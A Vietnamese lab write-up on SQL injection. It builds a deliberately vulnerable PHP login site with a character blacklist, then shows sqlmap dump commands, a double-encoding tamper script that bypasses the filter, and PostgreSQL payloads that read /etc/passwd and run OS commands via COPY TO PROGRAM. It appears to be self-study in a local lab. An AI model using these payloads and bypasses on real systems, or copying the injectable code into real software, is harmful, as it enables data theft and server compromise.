# SQLi

# 1. Tạo case SQLi dump data số lượng lớn

## 1.1 Sử dụng hàm random để thêm dữ liệu lớn vào Database

**Code sử dụng hàm random để thêm thông tin**

```js
import mysql.connector  
import random  
import string  
from faker import Faker  
  
fake = Faker('vi_VN')  # Tạo dữ liệu tiếng Việt  
  
# Kết nối tới MySQL  
conn = mysql.connector.connect(  
    host='localhost',  
    user='root',  
    password='Phuc00000@',   # <-- Thay bằng mật khẩu của bạn  
    database='thongtinNTCS'  
)  
cursor = conn.cursor()  
  
# Hàm tạo username ngắn gọn từ họ tên  
def generate_username(fullname):  
    name_parts = fullname.lower().split()  
    if len(name_parts) >= 2:  
        return name_parts[-1] + random.choice(name_parts[:-1])[0] + str(random.randint(10,99))  
    return ''.join(random.choices(string.ascii_lowercase, k=6))  
  
# Hàm tạo mật khẩu ngẫu nhiên (chưa mã hóa)  
def generate_password(length=8):  
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))  
  
# Thêm 1000 user  
for _ in range(1000):  
    fullname = fake.name()  
    username = generate_username(fullname)  
    password = generate_password()  
    email = f"{username}@example.com"  
    phone = fake.phone_number()  
  
    sql = """  
        INSERT INTO users (username, password, email, phone, fullname)        VALUES (%s, %s, %s, %s, %s)    """  
    values = (username, password, email, phone, fullname)  
    cursor.execute(sql, values)  
  
conn.commit()  
print("Đã thêm 1000 người dùng vào bảng users.")  
cursor.close()  
conn.close()
```

### **Thành phần chính:**

#### 1. Hàm tạo username từ họ tên

```js
def generate_username(fullname):
    name_parts = fullname.lower().split()
    if len(name_parts) >= 2:
        return name_parts[-1] + random.choice(name_parts[:-1])[0] + str(random.randint(10,99))
    return ''.join(random.choices(string.ascii_lowercase, k=6))
```

- `fullname.lower().split()` → chuyển tên thành chữ thường và tách thành list (ví dụ `"Nguyễn Văn A"` → `["nguyễn", "văn", "a"]`).
- Nếu tên có từ 2 phần trở lên:
    - Lấy **họ cuối** (`name_parts[-1]`, ví dụ `"a"`)

    - Ghép với ký tự đầu của một trong các từ còn lại (`random.choice(name_parts[:-1])[0]`)

    - Thêm 2 số ngẫu nhiên (`random.randint(10,99)`)

    - Ví dụ: `"a" + "n" + "42"` → `"an42"`.

- Nếu tên chỉ có 1 phần → tạo username random 6 ký tự thường.

#### 2. Hàm tạo mật khẩu ngẫu nhiên

```js
def generate_password(length=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))
```

- Sinh chuỗi dài `length` (mặc định 8) gồm chữ cái + số.
    
- Ví dụ: `"Ab9xTy2Q"`.

#### 3. Thêm 1000 bản ghi

```js
for _ in range(1000):
    fullname = fake.name()
    username = generate_username(fullname)
    password = generate_password()
    email = f"{username}@example.com"
    phone = fake.phone_number()

    sql = """
        INSERT INTO users (username, password, email, phone, fullname)
        VALUES (%s, %s, %s, %s, %s)
    """
    values = (username, password, email, phone, fullname)
    cursor.execute(sql, values)
```

- Vòng lặp chạy 1000 lần.
- Mỗi lần:
    1. `fake.name()` → tạo tên tiếng Việt.
        
    2. `generate_username()` → tạo username dựa vào tên.
        
    3. `generate_password()` → tạo password ngẫu nhiên.
        
    4. Email = `<username>@example.com`.
        
    5. `fake.phone_number()` → số điện thoại VN.
        
    6. Thực hiện `INSERT` vào bảng `users`.

#### **Database sau khi thêm thông tin**

![1](image/1.png)

## 1.2 Tạo một trang web cơ bản dính SQLi 

### 1.`Login.php`

```js
<?php  
// login.php  
$host = "localhost";  
$user = "root";  
$pass = "Phuc00000@";  
$db = "thongtinNTCS";  
  
$conn = new mysqli($host, $user, $pass, $db);  
if ($conn->connect_error) {  
    die("Connection failed: " . $conn->connect_error);  
}  
  
// Bộ lọc chặn ký tự đặc biệt (trên raw URL, chưa decode)  
function apply_filters_raw($input) {  
    // Chặn nếu phát hiện ký tự đặc biệt ở dạng thô  
    $blacklist_chars = ["'", '"', ";", "--", "#", "/*", "*/", "\\", "`","="];  
  
    foreach ($blacklist_chars as $char) {  
        if (strpos($input, $char) !== false) {  
            die("Blocked by filter: $char");  
        }  
    }  
    return urldecode($input); // Sau khi lọc xong mới decode  
}  
  
// Lấy raw query string  
$raw_query = $_SERVER['QUERY_STRING'];  
parse_str($raw_query, $params); // Parse thủ công  
  
$username = isset($params['username']) ? apply_filters_raw($params['username']) : '';  
$password = isset($params['password']) ? apply_filters_raw($params['password']) : '';  
  
if ($username && $password) {  
    // ⚠️ LỖ HỔNG: không dùng Prepared Statement    $sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";  
    $result = $conn->query($sql);  
  
    if ($row = $result->fetch_assoc()) {  
        // Đăng nhập thành công, chuyển hướng kèm tham số id  
        header("Location: welcome.php?id=" . urlencode($row['id']));  
        exit();  
    } else {  
        echo "<h2>Đăng nhập thất bại!</h2>";  
    }  
}  
?>  
  
<form method="GET">  
    <h3>Đăng nhập</h3>  
    <label>Username:</label><br>  
    <input type="text" name="username" required><br>  
    <label>Password:</label><br>  
    <input type="text" name="password" required><br>  
    <input type="submit" value="Đăng nhập">  
</form>
```

#### Giải thích code

#### 1. Kết nối MySQL

```js
$host = "localhost";
$user = "root";
$pass = "Phuc00000@";
$db = "thongtinNTCS";

$conn = new mysqli($host, $user, $pass, $db);
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
```

- **`new mysqli(...)`**: Kết nối tới MySQL server với thông tin host, username, password, database.
    
- **`if ($conn->connect_error)`**: Kiểm tra nếu kết nối lỗi thì dừng script và in ra lỗi.
#### 2. Bộ lọc

```js
function apply_filters_raw($input) {
    $blacklist_chars = ["'", '"', ";", "--", "#", "/*", "*/", "\\", "`","="];

    foreach ($blacklist_chars as $char) {
        if (strpos($input, $char) !== false) {
            die("Blocked by filter: $char");
        }
    }
    return urldecode($input);
}
```

- **Ý tưởng:** Lọc ký tự nguy hiểm **trên chuỗi gốc từ URL (raw)**, chưa decode.
    
- **`$blacklist_chars`**: Danh sách các ký tự bị cấm vì thường được dùng trong SQLi.
    
- **`strpos($input, $char) !== false`**: Nếu phát hiện ký tự bị cấm thì dừng và in ra `"Blocked by filter: $char"`.
    
- **`urldecode($input)`**: Sau khi lọc mới decode để lấy giá trị thực.

#### 3. Thực thi SQL

```js
if ($username && $password) {
    $sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";
    $result = $conn->query($sql);
```

⚠ **LỖ HỔNG:** `$username` và `$password` được nối trực tiếp vào câu SQL → **SQL Injection** nếu bypass được filter.

#### **Trang web đăng nhập**

![2](image/2.png)

#### **Bypass filter**

![3](image/3.png)

![4](image/4.png)

### 2. `welcome.php`

```js
<?php  
// welcome.php  
$host = "localhost";  
$user = "root";  
$pass = "Phuc00000@";  
$db   = "thongtinNTCS";  
  
$conn = new mysqli($host, $user, $pass, $db);  
if ($conn->connect_error) {  
    die("Connection failed: " . $conn->connect_error);  
}  
  
// Hàm lọc ký tự đặc biệt cho id  
function apply_filters_loose($input) {  
    $blacklist_chars = ["'", '"', ";", "--", "#", "/*", "*/", "\\", "`", "="];  
  
    foreach ($blacklist_chars as $char) {  
        if (strpos($input, $char) !== false) { // sửa ở đây  
            die("Blocked by filter: $char");  
        }  
    }  
  
    return urldecode($input);  
}  
  
  
if (isset($_GET['id'])) {  
    $id = apply_filters_loose($_GET['id']);  
  
    // ⚠️ LỖ HỔNG: Không Prepared Statement    $sql = "SELECT * FROM users WHERE id=$id";  
    $result = $conn->query($sql);  
  
    echo "<h2>Kết quả truy vấn:</h2>";  
  
    if ($result && $result->num_rows > 0) {  
        while ($row = $result->fetch_assoc()) {  
            echo "<h3>Chào mừng sinh viên: " . htmlspecialchars($row['username']) . "</h3>";  
            echo "<p><b>ID:</b> " . htmlspecialchars($row['id']) . "</p>";  
            echo "<p><b>Email:</b> " . htmlspecialchars($row['email']) . "</p>";  
            echo "<p><b>Username:</b> " . htmlspecialchars($row['username']) . "</p>";  
            echo "<p><b>Password:</b> " . htmlspecialchars($row['password']) . "</p>";  
            echo "<p><b>Phone:</b> " . htmlspecialchars($row['phone']) . "</p>";  
            echo "<p><b>Fullname:</b> " . htmlspecialchars($row['fullname']) . "</p>";  
        }  
    } else {  
        echo "<h3 style='color:red;'>ID không hợp lệ hoặc không tồn tại!</h3>";  
    }  
} else {  
    echo "<h3>Vui lòng cung cấp tham số id trên URL.</h3>";  
}  
?>
```


**Trang web sau khi đăng nhập**

![5](image/5.png)


# 2. Dùng SQLmap để dump data


## 2.1 Các câu lệnh trên cơ bản sử dụng trên SQSQLmap

#### 1. Liệt kê Database

```js
python sqlmap.py -u "http://localhost/login.php?username=abc&password=123" -p username --dbs
```

#### 2. Liệt kê bảng trong một database

```js
python sqlmap.py -u "http://localhost/login.php?username=abc&password=123" -p username -D ten_database --tables
```

#### 3. Liệt kê cột trong một bảng

```js
python sqlmap.py -u "http://localhost/login.php?username=abc&password=123" -p username -D ten_database -T ten_table --columns
```

#### 4. Dump dữ liệu một số cột

```js
python sqlmap.py -u "http://localhost/login.php?username=abc&password=123" -p username -D ten_database -T ten_table -C id,username,password --dump
```


## 2.2 Sử dụng custom tamper script

### 1. Giải thich về custom tamper script

**Custom tamper script** là một **script Python** để **biến đổi payload trước khi gửi đến server**

- **Bypass các cơ chế bảo vệ / filter** của web (ví dụ: WAF, PHP blacklist ký tự).
    
- **Thay đổi cách SQLMap gửi payload** mà vẫn giữ nguyên logic tấn công SQL Injection.

**Ví dụ:**

```js
python sqlmap.py -u "http://localhost:8080/dump_SQLi/welcome.php?id=1" --flush-session --dbs --tamper=raw_bypass_double.py
```

**Code tamper**

```js
from lib.core.enums import PRIORITY

import urllib.parse

__priority__ = PRIORITY.NORMAL

def tamper(payload, **kwargs):

    if payload:

        blacklist = ["'", '"', ";", "--", "#", "/*", "*/", "\\", "`"]

        for char in blacklist:
            encoded_once = urllib.parse.quote(char)
            encoded_twice = urllib.parse.quote(encoded_once)
            payload = payload.replace(char, encoded_twice)

    return payload
```

**Giải thích ý chính:**

```js
        for char in blacklist:
            encoded_once = urllib.parse.quote(char)
            encoded_twice = urllib.parse.quote(encoded_once)
            payload = payload.replace(char, encoded_twice)
```

- Lặp qua từng ký tự/chuỗi trong `blacklist`.
    
- **`encoded_once = urllib.parse.quote(char)`**: encode ký tự thành dạng URL (`'` → `%27`).
    
- **`encoded_twice = urllib.parse.quote(encoded_once)`**: encode lần nữa (`%27` → `%2527`) để **bypass filter PHP decode 1 lần**.
    
- **`payload = payload.replace(char, encoded_twice)`**: thay ký tự gốc trong payload bằng phiên bản double-encoded.

### 2. Thực hành 

Trang web đang bị filter bởi 

```js
$blacklist_chars = ["'", '"', ";", "--", "#", "/*", "*/", "\\", "`", "="];
```

- Khi dump data bằng cách bình thường thì sẽ không trả về kết quả được.  

![6](image/6.png)

- Sử dụng **custom tamper script** để Bypass

![7](image/7.png)

- Lấy ra các bản ghi 

![8](image/8.png)


# 3. SQLi với MSSQL, Postgre, Oracle

## 3.1 Postgre

Dựng trang web đăng nhập bằng **Docker** với Database là Postgre

```js
<?php
// login.php

// Kết nối PostgreSQL
$host = "db"; // service name trong docker-compose
$port = "5432";
$dbname = "sqli_lab";
$user = "testuser";
$pass = "testpass";

$conn = pg_connect("host=$host port=$port dbname=$dbname user=$user passwor>if (!$conn) {
    die("Kết nối thất bại: " . pg_last_error());
}

// Lấy input từ GET
$username = isset($_GET['username']) ? $_GET['username'] : '';
$password = isset($_GET['password']) ? $_GET['password'] : '';

// Không lọc gì để dễ khai thác SQLi
$username_filtered = $username;
$password_filtered = $password;

// Lỗ hổng SQLi
$sql = "SELECT * FROM users WHERE username = '$username_filtered' AND passw>$result = pg_query($conn, $sql);

if ($row = pg_fetch_assoc($result)) {
    echo "<h2>Login thành công!</h2>";
    echo "<p>Xin chào, <strong>" . htmlspecialchars($row['username']) . "</>} else {
    echo "<h2>Đăng nhập thất bại!</h2>";
}
?>

<form method="GET">
    <h3>Đăng nhập</h3>
    <label>Username:</label><br>
    <input type="text" name="username" required><br>
    <label>Password:</label><br>
    <input type="text" name="password" required><br>
    <input type="submit" value="Đăng nhập">
</form>
```


![9](image/9.png)

### **Thực hiện khai thác trang web**

#### 1. Khai thác bằng các câu lệnh union

```js
' union select 1,version(),'c','d'-- -
```

![10](image/10.png)

**Thực hiện RCE**

```js
' union select 1,version(),'c',pg_read_file('/etc/passwd');-- -
```

![11](image/11.png)

#### 2. Khai thác bằng Stack Query

- Ghi file qua **Stack query**

```js
'; COPY (SELECT '') TO PROGRAM 'id > /tmp/out.txt'; -- -
```

- **Thực hiện trên trang web**

![12](image/12.png)

- **Kiểm tra file có tồn tại không**

![13](image/13.png)
